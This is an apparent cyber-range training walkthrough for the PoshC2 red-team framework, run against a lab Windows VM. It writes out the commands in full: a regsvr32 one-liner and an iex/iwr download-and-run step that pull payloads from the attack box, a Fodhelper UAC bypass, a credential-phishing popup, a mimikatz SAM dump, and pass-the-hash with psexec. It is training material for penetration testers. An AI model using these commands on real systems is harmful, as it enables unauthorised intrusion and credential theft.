## **INTRODUCTION**

PoshC2 is a proxy aware C2 framework used to aid penetration testers with red teaming, post-exploitation, and lateral movement.

PoshC2 is primarily written in Python3 and follows a modular format to enable users to add their own modules and tools, allowing an extendible and flexible C2 framework. Out-of-the-box PoshC2 comes PowerShell/C# and Python2/Python3 implants with payloads written in PowerShell v2 and v4, C++ and C# source code, a variety of executables, DLLs and raw shellcode in addition to a Python2/Python3 payload. These enable C2 functionality on a wide range of devices and operating systems, including Windows, *nix, and OSX.

Other notable features of PoshC2 include:

- Consistent and Cross-Platform support using Docker.
    
- Highly configurable payloads, including default beacon times, jitter, kill dates, user agents, and more.
    
- A large number of payloads are generated out-of-the-box which are frequently updated.
    
- Shellcode containing in-build AMSI bypass and ETW patching for a high success rate and stealth.
    
- Auto-generated Apache Rewrite rules for use in a C2 proxy, protecting your C2 infrastructure and maintaining good operational security.
    
- A modular and extensible format allowing users to create or edit C#, PowerShell, or Python3 modules which can be run in-memory by the Implants.Notifications on receiving a successful Implant via Pushover or Slack.
    
- A comprehensive and maintained contextual help and an intelligent prompt with contextual auto-completion, history, and suggestions.
    
- Fully encrypted communications, protect the confidentiality and integrity of the C2 traffic even when communicating over HTTP.
    
- Client/Server format allows multiple team members to utilize a single C2 server.
    
- Extensive logging. Every action and response is timestamped and stored in a database with all relevant information such as user, host, implant number, etc. In addition to this, the C2 server output is directly logged to a separate file.
    
- PowerShell-less implants that do not use System.Management.Automation.dll using C# or Python2/Python3.
    
- A free and open-source SOCKS Proxy using SharpSocks.
    
- HTTP(S) and SMB named-pipe comms for implants combined with Implant Daisy-chaining for reaching networks that do not have access to the internet.
    

More information about the PoshC2 framework can be viewed from the GitHub repository:

- https://github.com/nettitude/PoshC2
    

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM with the PoshC2 framework installed in the `/opt/PoshC2` folder and some tools located in the `/home/rangeadmin/Downloads` folder.

Browser-based access is provided via the web service for GUI and ssh service for web shell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.55|rangeadmin|password_CR1|
|Windows|1921.68.125.75|rangeadmin|password_CR1|

For VPN access steps see the Rules section.

## **POSHC2 USAGE**

### Teamserver

Before starting the PoshC2 team server, there are some configurations that need to be applied. Log in to the Kali attack box, start a terminal session, and switch to the PoshC2 installation directory which is at `/opt/PoshC2` .

```
cd /opt/PoshC2
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/182bf8ba_00-cd-opt.png)

We need to create a new project and the command to do that looks like this:

```
posh-project -n <my-project-name>
```

For this scenario we shall call the project **red-team** and use the following command to set up the necessary configurations:

```
posh-project -n red-team
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/de6f5551_01-posh-project.png)

All project data and configuration are then stored in the project directory at `/var/poshc2/my-project-name` which in our case should be `/var/poshc2/red-team`.

## Project Folder

When a project is initiated, a distinct folder is generated to hold all relevant data and downloads related to that project, and it also includes exclusive encryption keys. As a result, if you have shellcode that's already set up for one project, it won't be able to communicate with another project since the encryption keys won't be the same. This precaution is in place to guarantee that only the intended payloads can connect to the designated servers.

You can edit the configuration file in **nano** for your current project by issuing the following command:

```
posh-config --nano
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/e950e2f0_02-config-default.png)

If you would like to open the configuration file in **vim** then simply issue the following command:

```
posh-config
```

Some common options to change include:

|   |   |
|---|---|
|Configuration Name|Description|
|**PayloadCommsHost**|This is the URL list that you want to use for all C2 communications that the payloads will beacon out to.|
|**DomainFrontHeader**|If Domain Fronting is being used, this will be the value of the HTTP **Host** headers.|
|**KillDate**|This is the date that all persistence and implants will stop beaconing.|
|**Jitter**|The beacon period jitter value as a decimal (e.g. 0.2 = 20% = between 4 and 6s if the beacon is 5s).|
|**DefaultSleep**|The default beacon period for new implants.|
|**EnableNotifications**|Enable notifications for when a new implant connects (requires ClockworkSMS or Pushover to be set up).|
|**NotificationsProjectName**|A prefix for notifications to identify this server.|
|**DefaultMigrationProcess**|For generated payloads that migrate into a new process, this is the process that is spawned and migrated into.|
|**UserAgent**|The UserAgent to use for HTTP(S) communications.|

https://poshc2.readthedocs.io/en/latest/install_and_setup/config-and-starting.html

We will need to modify the **PayloadCommsHost** to reflect the IP of the attack box which is **192.168.125.55**. The configuration should look like this after making the changes:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/62c456ab_03-config-comm.png)

Save and close the file to apply the changes.

## Running PoshC2

Once PoshC2 has been configured, launch the team server by running the following command:

```
posh-server
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/266815ea_04-posh-start.png)![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/659d739c_05-posh-start.png)

We should get a confirmation that the server has started on the bind IP of 0.0.0.0 and is listening on port 443 as per our configuration file.

## Implant Handler

The Implant-Handler is used to interact with the C2 Server and any Implants. To interact with the implant handler, and because of how PoshC2 operates when issuing a command on the implant handler and receiving the output on the team server side, I recommend splitting the terminal either side-by-side by doing `Ctrl+Shift+D` to split it horizontally or `Ctrl+Shift+R` to split it vertically. In the new split screen switch to the `/opt/PoshC2` directory and start the implant handler with the following command:

```
posh
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/2163af73_06-posh-handler.png)

It will prompt for a username. This is only used for logging and tracking purposes.

We can supply it with any username we want. For the scenario, we will use **neo**.

Back on the team server, you will see a notification that the user has logged in.

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/eb378d09_08-posh-handler.png)

On the implant handler side, we should get a notification that currently no implants are running.

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/ebdcf284_07-posh-handler.png)

## Payloads Generation

PoshC2 automatically generates all the payloads in its arsenal at the start of the team server and stores the files in the `/var/poshc2/<project_name>/payloads`. We can switch over to our project directory where the payloads are, and issue the **ls** command to view all the various payloads that we have access to.

```
cd /var/poshc2/red-team/payloads
ls
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/7746b9c7_09-payload-dir.png)

For this scenario, we shall be using the `rg_sct.xml` payload against the Windows target for initial access. We will leverage other payloads for some activities as we move further along in the scenario.

> NOTE: From testing it was observed that not all payloads share the same functionalities. As this is an introductory scenario we will not cover all functionalities in each payload and highly recommend the participant to try out the capabilities of the various payloads before using them for engagements.

The easiest way to serve the payloads is by hosting them through an HTTP Server. We can leverage Python to get that up and running from within the `payloads` directory on port 9090:

```
python3 -m http.server 9090
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/024764e8_10-python-server.png)

Now we will log on to the Windows target box and start a `cmd` prompt from where we can run the following one-liner command to execute the payload directly into memory without copying any file to the target:

```
regsvr32 /s /n /u /i:http://192.168.125.55:9090/rg_sct.xml scrobj.dll
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/1bd3d91c_11-regsrv32.png)

Switching back to the Kali attack box, we should see that a new implant has connected to the team server session.

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/b7052e29_12-callback2.png)

Likewise, on the implant handler session, we should see an implant with ID 1 connected. To interact with this implant we issue the implant ID as shown below:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/51ad4ce2_13-interact-implant2.png)

We can run the **help** command in the implant handler session to view a list of commands and modules we can use to interact with the implant.

```
help
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/e5ebb384_14-help.png)

If we would like to search for a particular command or module and its usage we can use the **searchhelp** command

```
searchhelp <command/module>
```

For example, to look for any command or module that uses the string '**migrate'** we can issue the following command in the implant handler session:

```
searchhelp migrate
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/06cc3ce9_15-searchhelp.png)

## Host Enumeration

PoshC2 comes with some inbuilt host enumeration commands. We can get information about the target computer by issuing the following command in the implant handler session:

```
get-computerinfo
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/20c3b58e_16-getcompinfo.png)

On the team server session, we get the output of the above command showing information about the OS version, architecture, network adaptors, and more:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/a4f4cfcb_17-getcompinfo.png)

We can get information about the users that are on the target with the following command in the implant handler session:

```
get-userinfo
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/c4be7a48_18-getuserinfo.png)

On the team server side, we get the output of the above command showing the local users and groups:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/80d9e7de_19-getuserinfo.png)

It is helpful to know what services are running on a target as they may be an avenue of abuse to escalate privileges. We can get all the services that are running on the target box by issuing the following command on the implant handler session:

```
get-allservices
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/0ba4e017_20-getallservices.png)

On the team server side, we can see the output of the above command showing the various services that are configured on the target:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/d79ccf40_21-getallservices.png)

PoshC2 has a module to check the EDR that is running on the target box. Run the following command on the implant handler session:

```
invoke-edrchecker
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/711f78eb_22-edrchecker.png)

On the team server session, we should get the output of the above command that indicates that there is no EDR running on the target:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/93b3496b_23-edrchecker.png)

We can also look for known vulnerabilities on the target by issuing the following command in the implant handler session:

```
find-allvulns
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/6e0ab5ae_24-findallvulns.png)

On the team server session, we can see the output of the above command showing that there are no Common Vulnerabilities and Exposures (CVE) vulnerabilities that could be used to exploit the box further:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/cc2b3051_25-findallvulns.png)

PoshC2 has an inbuilt module to get screenshots of the target's Desktop environment. This can be beneficial in an engagement to view documents and applications the target users could use on their workstations.

Run the following command in the implant handler session to take a screenshot:

```
get-screenshot
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/ce68d74d_26-getscreenshot.png)

On the team server session, we get a confirmation that the screenshot is taken and the full path to the image stored on the Kali attack box:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/8f7915cd_27-getscreenshot.png)

Screenshots get stored in the project folder under the downloads directory which would be `/var/poshc2/red-team/downloads` in our case. We can use the **open** command in a new bash terminal with the path to the screenshot to view it.

```
open <path-to-file>
```

```
open /var/poshc2/red-team/downloads/rangeadmin-02162023153341_kqcGnsN4Qpzh41f.png
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/4513eb58_28-getscreenshot.png)

## Privilege Escalation

PoshC2 has some modules we can leverage to gain privileges on the target machine. A neat technique is by using the `cred-popper` module that pops a window on the target's environment requesting their username and password. If the victim puts in the correct credentials we can technically gain privileges on the box based on the user's privileges.

Let us run the following command on the implant handler session:

```
cred-popper
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/546362b1_31-credpopper.png)

As mentioned earlier, this will pop up a message box on the target requesting them to key in their credentials. We can switch over to the Windows target box and put in the credentials we have been provided for the **rangeadmin** user:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/5134d899_32-credpopper.png)

Once we have keyed in the credentials and clicked on the **Ok** button we can switch back to the Kali attack box and we should see a confirmation of the cred-popper running in the background:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/18e87725_33credpopper.png)

To be able to view the credentials that were keyed in we can run the following command on the implant handler session:

```
get-creds
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/33a40d5a_34-getcreds.png)

On the team server session, we should get any credential material that may have been keyed in, which in our case would be the password for the **rangeadmin** user:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/71c7f1eb_35-getcreds.png)

Another module that PoshC2 has for privilege escalation uses the **PowerUp** script to check for all configurations that could be there on the target that we could possibly leverage to escalate our privileges.

Run the following command in the implant handler session:

```
invoke-allchecks
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/e7a589ec_29-invokeallchecks.png)

On the team server side, we can see the output of the above command and one thing that stands out is that we can run a UAC Bypass attack to elevate privileges:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/16892295_30-invokeallchecks3.png)

With this knowledge, we can verify the current privileges we have with the implant. Run the following command on the implant handler session:

```
whoami /priv
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/66e44bc8_36-whoami-priv.png)

> Note: PoshC2 will alert you whenever you run a command that will be OSPEC bad. These are commands that may be monitored by a SOC team and can potentially create an alert that will burn the operation.

Go ahead and accept the warning to execute the command on the target. The output of the command is visible on the team server session:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/ad15333a_36-whoami-priv2.png)

We can confirm that the current session is not running with elevated privileges. We can further test this by running the PoshC2 inbuilt command to check running processes on the target. Run the following command on the implant handler session:

```
ps
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/7e0f61ca_37-ps.png)

On the server side, we can see the output of the above command and one thing that stands out is that we cannot see the user that is running some of the processes:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/85afb988_38-ps2.png)

Had we been running with elevated privileges, we would be able to read the information of all processes and get the details of users that are running those specific processes.

To do the UAC Bypass we will leverage a modified version of the following script which leverages the Fodhelper UAC Bypass technique :

- https://github.com/winscripting/UAC-bypass/blob/master/FodhelperBypass.ps1
    

The script is already provided for you on the Kali attack box and is located in the `Downloads` folder of the **rangeadmin** user. Start a new terminal and switch into the directory and confirm the file exists:

```
cd ~/Downloads
ls
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/591f516b_40-cd-downloads.png)![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/841c843d_41-ls.png)

Using your preferred editor, open the `Bypass-UAC.ps1` file to make some changes.

```
nano Bypas-UAC.ps1
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/3391281b_42-bypass-script.png)

From the screenshot above, there is a line that indicates the path to the program to run that is set as `[path-to-exe-on-target]`. We need to replace this with the path to the executable that we would like to run, which in our case will be a .NET version of a PoshC2 payload. For this scenario we shall be using the following path:

```
C:\Users\rangeadmin\Sharp_v4_dropper_x64.exe
```

The script should now look like this:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/be159142_42-ls2.png)

Save the file and exit the editor. We will host this file using a Python HTTP Server running on port 7070:

```
python3 -m http.server 7070
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/e0bbf3b4_43-python-server.png)

Now that we have the PowerShell script ready, we need to ensure that the .NET version of the PoshC2 payload is on the target box at the specified path.

We will use the inbuilt PoshC2 **upload-file** command to achieve this. Run the following commands on the implant handler session:

```
upload-file
Sharp_v4_dropper_x64.exe
C:\Users\rangeadmin\Sharp_v4_dropper_x64.exe
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/0d098af6_39-upload.png)

On the server side, we get a confirmation that the file has been uploaded to the specified path

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/a7a4ad34_39-upload2.png)

We now have everything ready for us to be able to do the UAC Bypass attack and escalate our privileges on the target.

On the implant handler side, we can issue the following PowerShell command to launch the attack:

```
iex (iwr -useb http://192.168.125.55:7070/Bypass-UAC.ps1)
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/f6b032f6_44-iex-bypassuac2.png)

On the server side, we get a confirmation that the script has been executed and we receive a new session running as a .NET implant.

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/c743f40c_44-iex-bypassuac.png)

On the implant handler session, we can run the **back** command to view all the connected sessions.

```
back
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/bc9727b1_45-back.png)

Note that the new session we got is running as `WINDOWS\rangeadmin*`. The * indicates a session running in a high integrity level. We can supply the session ID of the new implant, 2 in my case, to be able to interact with the implant.

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/175ceb24_46-interact2.png)

> NOTE: As was mentioned earlier in the scenario, some commands or functions do not work properly in different payload types. One classic example is the **whoami** command, which fails to run in the .NET payload.

In order to verify that we have elevated privileges, we can run the **ps** command and see if we can read the user context processes are running as.

```
ps
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/a507f740_63-elevated-ps.png)

On the server session, we can see the output of the above command:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/4a18dbc8_64-elevated-ps2.png)

We have managed to escalate privileges on the target box as we can read the user context processes are running as.

## Credentials/Tokens

With the elevated session, we can dump out the credentials of the local users on the box using the inbuilt `mimikatz` module. We can run the following command on the implant handler session:

```
mimikatz Command "token::elevate lsadump::sam"
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/eebaf0a6_51-mimikatz.png)

On the server session, we get the output of the above command:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/ed629a8e_52-mimikatz2.png)

We are able to successfully retrieve the NTLM Hash for the local **Administrator** account on the target machine which is `e08ff48d839c36183e1f978c7ae3e866`.

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/246a6fb1_52-mimikatz4.png)

PoshC2 comes with a SOCK4a proxy module that leverages the SharpSocks utility. To use the SOCKS proxy, we need to execute the **sharpsocks** command on the implant handler as shown below and use the default parameters by hitting the `Enter` key until we get the output of the command we need to run on the Kali attack box to start the server.

> Do **NOT** answer the **“Are you ready to start the SharpSocks in the implant?”** until we have run the output command to start the server.

```
sharpsocks --uri http://192.168.125.55:8080 -beacon 2000 -insecure
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/7b4586f1_53-sharpsocks.png)

Copy the command generated, highlighted in the screenshot above, and open a new terminal session. Paste the command and run it:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/0c540abb_54-sharpsocks-cmd.png)

Back on the implant handler session, we can proceed to confirm `Yes` to start SharpSocks in the implant.

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/c62423a7_55-sharpsocks.png)

On the server session, we can see the SOCKS server is running.

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/737a1d8e_56-sharpsocks2.png)

Likewise, on the terminal where we started the SharpSocks server, we can see that the tunnels have been created.

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/69c5fdf9_57-sharpsocks3.png)

To utilize the proxy we need to make some configuration changes on the `proxychains4.conf` file on the Kali attack box. In a new terminal session, open the file with your favorite editor and make the change at the end to reflect the port that has been opened, in my case `43334`.

```
sudo nano /etc/proxychains4.conf
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/cb8d853d_58-proxychains.png)![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/2874d366_59-proxychains2.png)

Save the file and exit the editor.

With the proxychains configuration complete, we can use **psexec** from Impacket and the **Administartor** NTLM hash that we dumped to connect back to the box directly from the Kali attack box. This is a technique dubbed as **_Staying Off the Land_** whereby an operator avoids using anything on the target and instead leverages tools on their attack infrastructure to achieve their objectives.

On a new terminal session, switch to the directory where the Impacket tools are located:

```
cd /usr/share/doc/python3-impacket/examples
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/2ef124d2_60-cd-impacket.png)

We can now execute **psexec.py** and supply it with the NTLM hash of the local **Administrator** account of the target box. Ensure to append the proxychains command in front of the psexec command as below:

```
proxychains ./psexec.py -hashes :e08ff48d839c36183e1f978c7ae3e866 administrator@127.0.0.1
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/6e34d77d_58-proxychains2.png)

We should successfully have a **cmd** session running on the target box as the **NT Authority\SYSTEM** account.

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/26ad67d3_59-proxychains3.png)

To stop the socks server we can issue the **stopsocks** command on the implant handler session.

```
stopsocks
```

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/490c474e_65-stopsocks.png)

On the team server session, we get a confirmation that the SOCKS server is stopping:

![](https://cdn.cyberranges.com/public/user/63eb6ff6d63345001e56978f/0dcd5006_66-stopsocks2.png)

### **REFERENCES**

- https://github.com/nettitude/PoshC2
    
- https://poshc2.readthedocs.io/en/latest/index.html
    
- https://pentestlab.blog/2017/06/07/uac-bypass-fodhelper
    
- https://www.crowdstrike.com/blog/staying-off-the-land-methodology
    

### **CONCLUSION**

This brings us to the end of this scenario where we have gone through how to configure and use some of the features the PoshC2 Framework provides for post-exploitation activity.